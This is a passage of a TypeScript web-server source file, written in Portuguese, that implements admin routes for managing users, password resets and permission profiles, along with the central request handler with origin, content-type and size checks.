  'PUT /admin/usuarios': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'menu_usuarios');
    const t = await db().lerVarias(['Perfis']);
    const perfis = lerPerfis(t.Perfis);
    const usuarios = await db().lerFresco('Usuarios');
    const u = usuarios.find((x) => loginDe(x) === normalizarLogin(corpo.login));
    if (!u) throw new ErroHttp(404, 'Usuário não encontrado.');
    protegerAdministrador(s, u);
    const { _linha, ...linha } = u;
    if (corpo.nome !== undefined) linha.nome = limitar(corpo.nome).toUpperCase() || linha.nome;
    if (corpo.perfil !== undefined) {
      const escolhido = perfis.find((p) => p.nome === corpo.perfil);
      if (!escolhido) throw new ErroHttp(422, 'Perfil inválido.');
      conferirAlcance(s, escolhido);
      linha.perfil = corpo.perfil;
    }
    if (corpo.ativo !== undefined) linha.ativo = corpo.ativo ? 'Sim' : 'Não';
    const ehVoce = loginDe(u) === s.login;
    if (ehVoce && (linha.ativo !== 'Sim' || linha.perfil !== u.perfil)) {
      throw new ErroHttp(409, 'Você não pode desativar nem mudar o perfil do seu próprio usuário.');
    }
    const outrosAdmins = usuarios.filter((x) => loginDe(x) !== loginDe(u) && x.perfil === PERFIL_ADMIN && sim(x.ativo));
    if (u.perfil === PERFIL_ADMIN && (linha.perfil !== PERFIL_ADMIN || linha.ativo !== 'Sim') && !outrosAdmins.length) {
      throw new ErroHttp(409, 'É preciso ter pelo menos um administrador ativo.');
    }
    if (linha.ativo !== u.ativo || linha.perfil !== u.perfil) linha.versao_sessao = String((Number(u.versao_sessao) || 1) + 1);
    await db().atualizar('Usuarios', Number(_linha), linha);
    return resposta({ ok: true });
  },

  'POST /admin/usuarios/redefinir-senha': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'menu_usuarios');
    const usuarios = await db().lerFresco('Usuarios');
    const u = usuarios.find((x) => loginDe(x) === normalizarLogin(corpo.login));
    if (!u) throw new ErroHttp(404, 'Usuário não encontrado.');
    protegerAdministrador(s, u);
    const { _linha, ...linha } = u;
    const senha = gerarSenhaProvisoria();
    await db().atualizar('Usuarios', Number(_linha), {
      ...linha, senha_hash: await gerarHashSenha(senha), trocar_senha: 'Sim', tentativas: '0', bloqueado_ate: '',
      versao_sessao: String((Number(u.versao_sessao) || 1) + 1),
    });
    return resposta({ senha_provisoria: senha });
  },

  'GET /admin/perfis': async ({ req }) => {
    exigir(await sessaoAtual(req), 'menu_perfis');
    const t = await db().lerVarias(['Usuarios', 'Perfis']);
    const usuarios: Record<string, number> = {};
    for (const u of t.Usuarios) if (loginDe(u) && sim(u.ativo)) usuarios[u.perfil] = (usuarios[u.perfil] ?? 0) + 1;
    return resposta({ perfis: lerPerfis(t.Perfis), usuarios });
  },

  'PUT /admin/perfis': async ({ req, corpo }) => {
    const s = exigir(await sessaoAtual(req), 'menu_perfis');
    const recebidos: any[] = Array.isArray(corpo.perfis) ? corpo.perfis : [];
    const perfis = recebidos
      .map((p) => ({
        nome: limitar(p?.nome, 40),
        permissoes: TODAS_PERMISSOES.filter((x) => Array.isArray(p?.permissoes) && p.permissoes.includes(x)),
      }))
      .filter((p) => p.nome && p.nome !== PERFIL_ADMIN);
    const nomes = new Set(perfis.map((p) => p.nome));
    if (nomes.size !== perfis.length) throw new ErroHttp(422, 'Existem dois perfis com o mesmo nome.');
    const semMenu = perfis.find((p) => !p.permissoes.some((x) => x in MENUS));
    if (semMenu) throw new ErroHttp(422, `O perfil "${semMenu.nome}" precisa ter pelo menos um menu liberado.`);
    if (s.perfil !== PERFIL_ADMIN) {
      // Quem não é Administrador não mexe no próprio perfil nem libera o que ele mesmo não tem.
      const anteriores = new Map(lerPerfis(await db().lerFresco('Perfis')).map((p) => [p.nome, p.permissoes]));
      const antes = new Map([...anteriores].map(([n, l]) => [n, l.join(',')]));
      const proprio = perfis.find((p) => p.nome === s.perfil);
      if (!proprio || proprio.permissoes.join(',') !== antes.get(s.perfil)) {
        throw new ErroHttp(403, 'Só um Administrador pode mudar ou apagar o seu próprio perfil.');
      }
      // Só o que foi acrescentado precisa estar ao alcance de quem está mexendo.
      for (const p of perfis) {
        const novas = p.permissoes.filter((x) => !(anteriores.get(p.nome) ?? []).includes(x));
        if (novas.length) conferirAlcance(s, { nome: p.nome, permissoes: novas, fixo: false });
      }
    }
    const usuarios = await db().lerFresco('Usuarios');
    const emUso = usuarios.find((u) => u.perfil !== PERFIL_ADMIN && sim(u.ativo) && !nomes.has(u.perfil));
    if (emUso) throw new ErroHttp(409, `O perfil "${emUso.perfil}" está em uso por ${emUso.nome}. Mude o usuário antes de apagar o perfil.`);
    await db().substituirTudo('Perfis', [
      { nome: PERFIL_ADMIN, permissoes: TODAS_PERMISSOES.join(',') },
      ...perfis.map((p) => ({ nome: p.nome, permissoes: p.permissoes.join(',') })),
    ]);
    return resposta({ ok: true });
  },
};

async function sessaoAtualPorLinha(u: Linha): Promise<Sessao> {
  const perfis = lerPerfis(await db().ler('Perfis'));
  return {
    login: loginDe(u), nome: u.nome, perfil: u.perfil,
    permissoes: perfis.find((p) => p.nome === u.perfil)?.permissoes ?? [],
    trocar_senha: sim(u.trocar_senha),
  };
}

export async function tratarRequisicao(req: Request): Promise<Response> {
  try {
    const url = new URL(req.url);
    const caminho = url.pathname.replace(/^\/api/, '').replace(/\/+$/, '') || '/';
    const rota = rotas[`${req.method} ${caminho}`];
    if (!rota) throw new ErroHttp(404, 'Rota não encontrada.');
    // No site só de inscrição (SITE_ALVO=publico), o login e o painel não existem.
    if (process.env.SITE_ALVO === 'publico' && /^\/(admin|auth)(\/|$)/.test(caminho)) {
      throw new ErroHttp(404, 'Rota não encontrada.');
    }

    let corpo: any = {};
    if (req.method !== 'GET') {
      // Proteção contra envio a partir de outros sites.
      const origem = req.headers.get('origin');
      if (origem && new URL(origem).host !== url.host) throw new ErroHttp(403, 'Origem não permitida.');
      if (!(req.headers.get('content-type') ?? '').includes('application/json')) throw new ErroHttp(415, 'Formato inválido.');
      const texto = await req.text();
      if (texto.length > 200_000) throw new ErroHttp(413, 'Envio grande demais.');
      try {
        corpo = texto ? JSON.parse(texto) : {};
      } catch {
        throw new ErroHttp(400, 'Dados inválidos.');
      }
    }
    const liberadas = ['POST /visita', 'POST /auth/login', 'POST /auth/sair', 'GET /auth/eu', 'GET /admin/conexao', 'POST /admin/conexao/testar', 'PUT /admin/conexao'];
    estadoAtual = await prepararArmazenamento();
    if (estadoAtual.modo === 'configuracao') {
      if (caminho === '/publico' && req.method === 'GET') {
        return resposta({
          aparencia: APARENCIA_PADRAO, eventos: [], pontos: [], campos: [], configurando: true,
          listas: Object.fromEntries(Object.keys(TIPOS_LISTA).map((t) => [t, []])),
        });
      }
      if (!liberadas.includes(`${req.method} ${caminho}`)) throw new ErroHttp(503, 'O app ainda está sendo configurado. Tente mais tarde.');
    } else {
      try {
        await inicializar(`${estadoAtual.modo}|${estadoAtual.planilha_id}`);
      } catch (e) {
        // Planilha fora do ar: só login e conexão continuam, para o administrador consertar.
        if (!(e instanceof ErroConexao) || !liberadas.includes(`${req.method} ${caminho}`)) throw e;
      }
    }
    const seguro = url.protocol === 'https:';
    return await rota({ req, url, corpo, seguro });
  } catch (e) {
    if (e instanceof ErroHttp) return resposta({ erro: e.message, campos: e.campos }, e.status);
    if (e instanceof ErroOcupado) {
      return resposta({ erro: 'Muitas pessoas usando agora. Tente de novo em alguns segundos.', ocupado: true }, 503, { 'Retry-After': '3' });
    }
    if (e instanceof ErroConexao) {
      console.error(e);
      return resposta({ erro: 'O sistema está temporariamente fora do ar. Tente de novo em alguns minutos.' }, 503);
    }
    console.error(e);
    return resposta({ erro: 'Não foi possível concluir agora. Tente de novo em alguns segundos.' }, 500);
  }
}
